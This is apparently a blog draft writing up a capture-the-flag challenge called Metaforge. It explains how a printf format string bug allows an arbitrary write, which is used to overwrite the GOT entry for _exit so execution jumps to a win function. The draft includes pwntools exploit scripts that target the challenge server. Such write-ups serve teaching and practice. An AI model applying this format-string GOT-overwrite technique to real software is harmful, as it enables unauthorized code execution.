+++
title = 'Metaforge Write-Up - US Cyber Open 2025'
date = 2024-09-17
draft = true
+++
## Introduction
I wrote up Metaforge by LMS from the 2024 US Cyber Open

# Metaforge: Format Strings ret2win
Summary: *Metaforge has a printf vuln allowing the use of format strings to leak information such as pointers. Using this, an attacker is able to perform arbitrary writes, allowing her to modify values on the GOT (global offset table). Within the Metaforge binary, there is also a win function. Combining these two things, said attacker is able to perform a simple ret2win and receive the flag.*

### Helpful Resources: 
- HackTricks format strings guide was the #1 thing I used: https://book.hacktricks.xyz/binary-exploitation/format-strings
- most of my code came from: https://gist.github.com/anvbis/64907e4f90974c4bdd930baeb705dedf

# Process

### Beginning: 
1. Confirm the suspected format string vulnerability. For this challenge in particular, I suspected it would be this due to the challenge description. To confirm, I input "%p" to the prompt. It returned a memory address, confirming suceptibility to format strings
2. Enumerate more about the binary. I opened the binary in BinaryNinja to see all the functions. The "win" function is immediately apparent.
3. Research a starting point for payload generation. I used many of the following resources (and likely more) to understand where to start:
- https://cotonne.github.io/binary/2020/07/14/format-string.html
- https://python3-pwntools.readthedocs.io/en/latest/fmtstr.html
- https://github.com/ir0nstone/pwn-notes/blob/master/types/stack/format-string.md

The major takeaway from the resources was that pwntools has a "fmtstr_payload" function which will simplify this process heavily

### Creating the payload

I started with the following basic code block from Section 0 of https://gist.github.com/anvbis/64907e4f90974c4bdd930baeb705dedf: 

``` 
from pwn import *
context.binary = './chall'
elf = ELF("./chall")
p = elf.process()
#p = remote("0.cloud.chals.io",30732)
offset = <<offset>>
writes = {
    <<address>> : <<what to write>> 
}
payload = fmtstr_payload(offset, writes, write_size='short')
p.readuntil("enough\n") # where the input goes
p.send(payload)
p.sendline('')
p.interactive()
```

First, we have to determine the offset of the user input on the stack. I will do so by setting a breakpoint after the user input is taken, and the inspecting the stack. I set the breakpoint on the 'mov' instruction via `b *main+164` and then run the command with an input of all A's (hex value 0x41). Inspect the stack with `x/10 $sp` at the breakpoint reveals eight bytes of 0's  between the last value on the stack (0x60, the buffer size) and the beginning of the input, revealing the offset to be 8.

Note: as I worked through the problem, I used the line `gdb.attach(p, gdbscript='b * 0x000000000040127f')` to attach gdb to the program and break after the input.

Second, we need to determine what we are going to overwrite and with what. To make this decision, it is important to have a basic understand of something known as the "GOT". 
The GOT is the Global Offset Table-- a structure in Linux which allows symbols (i.e. puts or printf) to be linked to memory addresses in external libraries like libc. Addresses are saved into the GOT the first time that the symbol is called.  These address cannot be hard-coded by the compiler as the position is unknown prior to runtime. 
The GOT is important here as it is serves as an intermediary between the symbol in the code and the ultimate address that is called. Since the symbol will refer to the GOT, it can lead to interesting results if an attacker is able to overwrite these addresses, and, in this case, we have established arbitrary write abilities. The last step that is required is to determine a potential address that would be helpful to overwrite. To be helpful in this instance, the address would need to fulfill two qualities: (1) the address needs to already be resolved in the GOT and (2) the address needs to be called after the input is taken in and, therefore, the arbitrary write is performed. In this instance, we luckily have a symbol that fits these criteria: "_exit".

Third, we need to actually perform the overwrite. This is made very simple by pwntools. To get the address from our exit function, we can use ` elf.got['_exit']` to represent it. We can use `disass win` in gdb or look at the function in your favorite disassembler to get the address of the win function. It ends up being `0x401196`. Putting this together, we will overwrite the GOT entry for `_exit` with where we want it to go instead-- the win function. 

### Final exploit code
```
from pwn import *

context.binary = './chall'
elf = ELF("./chall")
#p = elf.process()
p = remote("0.cloud.chals.io",30732)

offset = 8

writes = {
    elf.got['_exit'] : 0x401196
}

payload = fmtstr_payload(offset, writes, write_size='short')
p.readuntil("enough\n")
p.send(payload)
p.sendline('')
p.interactive()
```